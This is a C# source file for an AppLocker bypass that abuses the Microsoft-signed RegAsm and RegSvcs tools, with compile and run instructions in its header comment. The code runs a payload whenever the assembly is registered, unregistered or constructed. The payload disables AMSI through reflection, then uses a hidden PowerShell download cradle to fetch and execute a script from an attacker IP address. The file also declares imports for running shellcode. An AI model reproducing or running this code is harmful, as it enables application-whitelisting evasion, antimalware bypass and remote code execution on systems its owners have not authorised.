/*
╔══════════════════════════════════════════════════════════════════════════════╗
║       APPLOCKER BYPASS — RegAsm / RegSvcs                                    ║
╠══════════════════════════════════════════════════════════════════════════════╣
║                                                                              ║
║  WHY THIS WORKS:                                                             ║
║  RegAsm.exe registers .NET assemblies as COM components.                     ║
║  RegSvcs.exe registers .NET assemblies as COM+ components.                   ║
║  Both are Microsoft-signed and whitelisted by default AppLocker policies.    ║
║                                                                              ║
║  When registering our DLL, they call [ComRegisterFunction] and               ║
║  [ComUnregisterFunction] methods — our payload lives there.                  ║
║                                                                              ║
║  COMPILE:                                                                    ║
║    C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe ^                 ║
║      /target:library /platform:x64 /unsafe ^                                ║
║      /keyfile:key.snk ^                                                      ║
║      /out:bypass.dll applocker_regasm.cs                                     ║
║                                                                              ║
║    NOTE: RegSvcs requires a strong-name key. Generate one:                   ║
║    C:\Windows\Microsoft.NET\Framework64\v4.0.30319\sn.exe -k key.snk        ║
║    (RegAsm works without it using /U flag)                                   ║
║                                                                              ║
║  EXECUTE (pick one):                                                         ║
║                                                                              ║
║    RegAsm (no admin needed with /U):                                         ║
║    C:\Windows\Microsoft.NET\Framework64\v4.0.30319\RegAsm.exe /U bypass.dll  ║
║                                                                              ║
║    RegSvcs (requires strong name):                                           ║
║    C:\Windows\Microsoft.NET\Framework64\v4.0.30319\RegSvcs.exe bypass.dll    ║
║                                                                              ║
╚══════════════════════════════════════════════════════════════════════════════╝
*/

using System;
using System.Net;
using System.Runtime.InteropServices;
using System.EnterpriseServices;

// Required attributes for COM registration
[assembly: ApplicationName("UpdateService")]
[assembly: ApplicationActivation(ActivationOption.Server)]

// COM-visible class
[ComVisible(true)]
[Guid("31D2B969-7608-426E-9D8E-A09FC2BF93A2")]  // Random GUID
[ClassInterface(ClassInterfaceType.None)]
[ProgId("UpdateService.Loader")]
public class Loader
{
    // ============================================================
    // CONFIG
    // ============================================================
    static string LHOST = "192.168.45.175";
    static string LPORT = "80";

    // ============================================================
    // Win32 API (for direct shellcode execution)
    // ============================================================
    [DllImport("kernel32.dll")]
    static extern IntPtr VirtualAlloc(IntPtr a, uint s, uint t, uint p);
    [DllImport("kernel32.dll")]
    static extern IntPtr CreateThread(IntPtr a, uint b, IntPtr c, IntPtr d, uint e, IntPtr f);
    [DllImport("kernel32.dll")]
    static extern uint WaitForSingleObject(IntPtr h, uint ms);

    // ============================================================
    // ENTRY POINTS — Called during COM registration/unregistration
    // ============================================================
    // RegAsm.exe calls these when registering or unregistering

    [ComRegisterFunction]
    public static void RegisterClass(string key)
    {
        RunPayload();
    }

    [ComUnregisterFunction]
    public static void UnregisterClass(string key)
    {
        RunPayload();
    }

    // Constructor — also called during RegSvcs registration
    public Loader()
    {
        RunPayload();
    }

    // ============================================================
    // PAYLOAD — Download cradle (change to shellcode if needed)
    // ============================================================
    static void RunPayload()
    {
        try
        {
            string url = "http://" + LHOST + ":" + LPORT + "/ps_runner_cradle.ps1";

            // Try PowerShell SDK first (CLM bypass)
            try
            {
                var rs = System.Management.Automation.Runspaces.RunspaceFactory.CreateRunspace();
                rs.Open();

                var a = System.Management.Automation.PowerShell.Create();
                a.Runspace = rs;
                a.AddScript("$t=[Ref].Assembly.GetTypes()|%{if($_.Name -like '*iUtils'){$_}};$f=$t.GetFields('NonPublic,Static')|?{$_.Name -like '*Context'};$f.SetValue($null,[IntPtr]::Zero)");
                a.Invoke(); a.Dispose();

                var ps = System.Management.Automation.PowerShell.Create();
                ps.Runspace = rs;
                ps.AddScript("IEX(New-Object Net.WebClient).DownloadString('" + url + "')");
                ps.Invoke(); ps.Dispose();
                rs.Close();
                return;
            }
            catch { }

            // Fallback: Process.Start
            var psi = new System.Diagnostics.ProcessStartInfo();
            psi.FileName = "powershell.exe";
            psi.Arguments = "-ep bypass -w hidden -nop -c \"IEX(New-Object Net.WebClient).DownloadString('" + url + "')\"";
            psi.WindowStyle = System.Diagnostics.ProcessWindowStyle.Hidden;
            psi.CreateNoWindow = true;
            System.Diagnostics.Process.Start(psi);
        }
        catch { }
    }
}
